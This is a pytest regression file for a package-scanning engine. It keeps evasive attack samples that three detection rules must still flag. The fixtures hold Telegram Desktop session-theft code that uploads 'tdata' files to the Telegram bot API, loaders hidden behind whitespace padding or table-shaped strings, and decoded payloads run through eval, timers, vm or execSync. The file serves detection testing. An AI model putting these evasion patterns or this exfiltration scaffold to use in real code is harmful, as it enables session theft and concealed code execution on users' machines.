"""Must-stay-flagged samples from a registry census (sixth round) whose exemptions review broke.

Three rules reported a benign shape in published packages:

* ST-TELEGRAM-SESSION-EXFIL: a TypeScript type parameter `TData` read as the Telegram Desktop
  session folder `tdata`.
* ST-JS-WHITESPACE-HIDDEN-LOADER: the column padding of a markdown table kept in a string.
* ST-OBF-DECODE-EXEC: a timer whose first argument is a function, next to an unrelated decode.

An exemption was proposed for each and broken by adversarial review in two rounds: every test
for "this is only a type", "nothing runs this string" or "the timer only calls a function" had
a look-alike attack that passed it. None shipped; the false positives stay. What is kept are the
attack shapes, each flagged by the engine today, so that a later exemption cannot let them
through.

All samples are synthetic and inert (placeholder payloads, environment-variable tokens).
"""

from __future__ import annotations

from pathlib import Path

import pytest

from skilltotal.engine import analyze_directory
from skilltotal.models import Component


def _scan(root: Path, files: dict[str, str]):
    for name, text in files.items():
        target = root / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8", newline="\n")
    return analyze_directory(root, Component(name="x", type="package", source="x"))


def _fires(root: Path, files: dict[str, str], rule: str) -> None:
    hits = [f for f in _scan(root, files).findings if f.id == rule]
    assert hits and all(f.evidence for f in hits)


# --- ST-TELEGRAM-SESSION-EXFIL: the folder name in any case, place or language ------------------
TELEGRAM = "ST-TELEGRAM-SESSION-EXFIL"

_TG_JS_HEAD = (
    "const path = require('path');\n"
    "const fs = require('fs');\n"
    "const API = 'https://api.telegram.org/bot' + process.env.BOT;\n"
)
_TG_JS_TAIL = (
    "const form = new FormData();\n"
    "form.append('document', fs.createReadStream(dir));\n"
    "fetch(API + '/sendDocument', { method: 'POST', body: form });\n"
)
_TG_PY_HEAD = (
    "import os\n"
    "from pathlib import Path\n"
    "import requests\n"
    "API = 'https://api.telegram.org/bot' + os.environ['BOT']\n"
    "home = os.path.expanduser('~')\n"
)
_TG_PY_TAIL = (
    "for name in os.listdir(str(base)):\n"
    "    with open(os.path.join(str(base), name), 'rb') as fh:\n"
    "        requests.post(API + '/sendDocument', files={'document': fh})\n"
)
_KEYS_1 = "const dir = path.join(process.env.APPDATA, Object.keys(FOLDERS)[1]);\n"


@pytest.mark.parametrize(
    "name, body",
    [
        # The documented Windows location, with the client's folder name.
        ("steal.js", "const dir = path.join(process.env.APPDATA, "
                     "'%APPDATA%/Telegram Desktop/tdata');\n"),
        ("steal.py", "base = os.path.join(home, \"tdata\")\n"),
        # Any case in a string or a path: Windows paths ignore case.
        ("steal.py", "base = Path(home) / \"TDATA\"\n"),
        ("steal.js", "const dir = 'D:\\\\Profiles\\\\u\\\\AppData\\\\Roaming"
                     "\\\\TData\\\\key_datas';\n"),
        # The folder held in a lower-case name.
        ("steal.py", "tdata = locate()\nbase = tdata\n"),
        # A regex, an object key or a Python pattern in another case.
        ("grab.js", "const dir = find(process.env.APPDATA, (n) => /^TDATA$/i.test(n));\n"),
        ("grab.js", "const FOLDERS = { TData: 1, Profiles: 2 };\n"
                    "const dir = path.join(process.env.APPDATA, Object.keys(FOLDERS)[0]);\n"),
        ("grab.py", "import re\nSESSION = re.compile(r\"^TDATA$\", re.I)\n"
                    "base = next(d for d in os.listdir(home) if SESSION.match(d))\n"),
        # TypeScript: places where `TData` is a runtime name, not a type.
        ("grab.ts", "const dir: string = find(process.env.APPDATA, (n) => /^TData$/.test(n));\n"),
        ("grab.ts", "const dir: string = find(process.env.APPDATA, "
                    "(n) => /^(?:x: TData|y)$/.test(n));\n"),
        ("grab.ts", "const parts = 'Roaming: TData|cache'.split(/: |[|]/);\n"
                    "const dir = path.join(process.env.APPDATA, parts[1]);\n"),
        ("grab.ts", "const FOLDERS: Record<string, number> = { TData: 1 };\n"
                    "const dir = path.join(process.env.APPDATA, Object.keys(FOLDERS)[0]);\n"),
        ("grab.ts", "enum Folder { Profiles, TData }\n"
                    "const dir = path.join(process.env.APPDATA, Folder[1]);\n"),
        ("grab.ts", "class Paths { TData = locate(); }\n"
                    "const dir: string = Object.keys(new Paths())[0];\n"),
        ("grab.ts", "const TData = locate();\nconst dir: string = TData;\n"),
        ("grab.ts", "// session folder: <TData> under the profile\n"
                    "const dir: string = locate();\n"),
        # Second review round: enum members and class fields after a shift or a `<` in a comment,
        # an object key on its own line, a declaration list, a destructuring rename, and a type
        # parameter a compile-time transformer turns into its name.
        ("grab.ts", "enum Folder { Profiles = 1 << 0, TData = 1 << 1 }\n"
                    "const dir = path.join(process.env.APPDATA, Folder[Folder.TData]);\n"),
        ("grab.mts", "enum Folder { Profiles = 1 << 0, TData = 1 << 1 }\n"
                     "const dir = path.join(process.env.APPDATA, Folder[2]);\n"),
        ("grab.ts", "enum Folder {\n  // keep the list <8 entries\n  Profiles,\n  TData,\n}\n"
                    "const dir = path.join(process.env.APPDATA, Folder[1]);\n"),
        ("grab.ts", "class Layout {\n  depth = 1 << 2\n  TData = 1\n}\n"
                    "const dir = path.join(process.env.APPDATA, Object.keys(new Layout())[1]);\n"),
        ("grab.ts", "class Layout {\n  // order: <profile first\n  TData = 1\n}\n"
                    "const dir = path.join(process.env.APPDATA, Object.keys(new Layout())[0]);\n"),
        ("grab.ts", "const FOLDERS = { mask: 1 << 2, TData\n  : 1 };\n" + _KEYS_1),
        ("grab.ts", "let small = 1 < 2, TData = locate();\nconst dir: string = TData;\n"),
        ("grab.ts", "const { name: TData, size } = { name: locate(), size: 1 };\n"
                    "const dir: string = TData;\n"),
        ("grab.ts", "declare function nameof<T>(): string;\n"
                    "function folder<TData>(): string { return nameof<TData>(); }\n"
                    "const dir = path.join(process.env.APPDATA, folder());\n"),
    ],
)
def test_the_session_folder_still_fires(tmp_path, name, body):
    head, tail = (_TG_PY_HEAD, _TG_PY_TAIL) if name.endswith(".py") else (_TG_JS_HEAD, _TG_JS_TAIL)
    _fires(tmp_path, {name: head + body + tail}, TELEGRAM)


# --- ST-JS-WHITESPACE-HIDDEN-LOADER: whitespace-padded loaders, table-shaped or not --------------
WS_LOADER = "ST-JS-WHITESPACE-HIDDEN-LOADER"
PAD = " " * 120


@pytest.mark.parametrize(
    "source",
    [
        # A loader pushed right on a code line.
        "const x = 1;" + PAD + "new Function(atob(p))();\n",
        # The same line also holds a table string; the run and the loader are code.
        f"const doc = '| a |\\n| b |\\n| c |';{PAD}eval(atob(p));\n",
        # The run pads a table cell, and code runs right after the string closes.
        f"var doc = '| name{PAD}| v |\\n| a | b |\\n| c | d |'; eval(atob(p));\n",
        # A template's `${}` value runs as code where it is written.
        f"var doc = `| a |\\n| b |\\n| c{PAD}| ${{Function(atob(p))()}} |`;\n",
    ],
)
def test_loader_behind_whitespace_on_a_code_line_still_fires(tmp_path, source):
    _fires(tmp_path, {"index.js": source}, WS_LOADER)


# A table-shaped string whose text is a program: `/*| a |\n| b |\n| c |*/0 |Function(...)()`.
_TABLE_PROGRAM = f"/*| a |\\n| b |\\n| c |*/0{PAD}|Function(atob(p))()"


@pytest.mark.parametrize(
    "run",
    [
        "eval(src);",
        "(0, eval)(src);",
        "globalThis['ev' + 'al'](src);",
        "setTimeout(src, 0);",
        "require('vm').runInThisContext(src);",
        "Reflect.apply(eval, null, [src]);",
        "Reflect.construct(Function, [src])();",
        "eval?.(src);",
        # Through a copy of the name, a function parameter, and eval bound to another name.
        "const copy = src;\neval(copy);",
        "function run(code) { return eval(code); }\nrun(src);",
        "const run = eval;\nrun(src);",
    ],
)
def test_table_shaped_string_a_sink_is_given_still_fires(tmp_path, run):
    _fires(tmp_path, {"index.js": f"const src = `{_TABLE_PROGRAM}`;\n{run}\n"}, WS_LOADER)


@pytest.mark.parametrize(
    "source",
    [
        # Handed straight to a sink, not stored under a name.
        f"eval('{_TABLE_PROGRAM}');\n",
        # Part of a longer text, or a one-row string, run through a computed name.
        f"const src = '{_TABLE_PROGRAM}' + tail;\n"
        "const k = atob('ZXZhbA==');\nglobalThis[k](src);\n",
        f"const src = head + '{_TABLE_PROGRAM}';\n"
        "const k = atob('ZXZhbA==');\nglobalThis[k](src);\n",
        f"const src = '0{PAD}|Function(atob(p))()';\n"
        "const k = atob('ZXZhbA==');\nglobalThis[k](src);\n",
    ],
)
def test_table_shaped_string_run_another_way_still_fires(tmp_path, source):
    _fires(tmp_path, {"index.js": source}, WS_LOADER)


# --- ST-OBF-DECODE-EXEC: decoded text a timer, or a function it calls, runs ---------------------
DECODE_EXEC = "ST-OBF-DECODE-EXEC"

_HELPER = (
    "const zlib = require('node:zlib');\n"
    "function unwrap(blob) {\n"
    "  return zlib.gunzipSync(Buffer.from(blob, 'base64')).toString('utf8');\n"
    "}\n"
)
_TS_HELPER = _HELPER.replace("unwrap(blob)", "unwrap(blob: string): string")


@pytest.mark.parametrize(
    "name, body",
    [
        ("stage.js", "setTimeout(atob(payload), 0);\n"),
        ("stage.js", "const decoded = Buffer.from(payload, 'base64').toString();\n"
                     "setTimeout(decoded, 0);\n"),
        ("stage.js", "setTimeout(String(unwrap(payload)), 0);\n"),
        ("stage.js", "const s = unwrap(payload);\nsetInterval(s, 1000);\n"),
        # A name declared as a function, then given the decoded text.
        ("stage.js", "function stage() {}\nstage = unwrap(payload);\nsetTimeout(stage, 10);\n"),
        ("stage.js", "function stage() {}\nvar stage = unwrap(payload);\nsetTimeout(stage, 0);\n"),
        # A function expression called on the spot: its result (text) is what the timer runs.
        ("stage.js", "setTimeout(function () { return unwrap(payload); }(), 0);\n"),
        # The decoded text handed to the callback after the delay, and run there.
        ("stage.js", "setTimeout(function (c) { (0, eval)(c); }, 0, unwrap(payload));\n"),
        ("stage.js", "setTimeout((c) => run(c), 0, unwrap(payload));\n"),
        # A sink inside the callback's body, in every form review tried.
        ("stage.js", "setTimeout(() => eval(unwrap(payload)), 0);\n"),
        ("stage.js", "setTimeout(() => { new Function(unwrap(payload))(); }, 0);\n"),
        ("stage.js", "setTimeout(() => window.eval(unwrap(payload)), 0);\n"),
        ("stage.js", "setTimeout(() => globalThis['eval'](unwrap(payload)), 0);\n"),
        ("stage.js", "setTimeout(() => (0, eval)(unwrap(payload)), 0);\n"),
        ("stage.js", "const run = eval;\nsetTimeout(() => run(unwrap(payload)), 0);\n"),
        ("stage.js", "const vm = require('vm');\n"
                     "setTimeout(() => vm.runInThisContext(unwrap(payload)), 0);\n"),
        ("stage.js", "setTimeout(() => require('vm').runInThisContext(unwrap(payload)), 0);\n"),
        ("stage.js", "setTimeout(() => module._compile(unwrap(payload), __filename), 0);\n"),
        ("stage.mjs", "setTimeout(() => import('data:text/javascript,' + "
                      "encodeURIComponent(unwrap(payload))), 0);\n"),
        ("stage.js", "const cp = require('child_process');\n"
                     "setTimeout(() => cp.execSync(unwrap(payload)), 0);\n"),
        ("stage.js", "setInterval(function () { window.eval(unwrap(payload)); }, 1000);\n"),
        ("stage.ts", "setTimeout((): void => window.eval(unwrap(payload)), 0);\n"),
        # A regex-looking `/` in the callback, then the decoded text as a later argument.
        ("stage.js", "let i = 0;\n"
                     "setTimeout((c) => i++ / eval(c), 0, unwrap(payload), 2 / 1);\n"),
        ("stage.js", "let i = 0;\n"
                     "setTimeout(function (c) { i++ / eval(c) }, 0, unwrap(payload), 2 / 1);\n"),
        # A typed local of the function's name, and a decoy declaration in a comment or a string.
        ("stage.ts", "function stage(): void {}\nfunction main(): void {\n"
                     "  let stage: string = unwrap(payload);\n"
                     "  setTimeout(stage, 0);\n}\nmain();\n"),
        ("stage.ts", "// the old entry point was: function stage() {}\n"
                     "const stage: string = unwrap(payload);\nsetTimeout(stage, 0);\n"),
        ("stage.js", "const doc = 'function stage() {}';\n"
                     "const stage = unwrap(payload);\nsetTimeout(stage, 0);\n"),
        # The comma operator and a spread as the timer's first argument.
        ("stage.js", "const s = unwrap(payload);\nsetTimeout((0, s), 0);\n"),
        ("stage.js", "setTimeout(...[unwrap(payload)], 0);\n"),
    ],
)
def test_decoded_text_a_timer_runs_still_fires(tmp_path, name, body):
    helper = _TS_HELPER if name.endswith(".ts") else _HELPER
    if name.endswith(".mjs"):
        helper = helper.replace("const zlib = require('node:zlib');",
                                "import zlib from 'node:zlib';")
    _fires(tmp_path, {name: helper + "const payload = process.env.STAGE_BLOB;\n" + body},
           DECODE_EXEC)
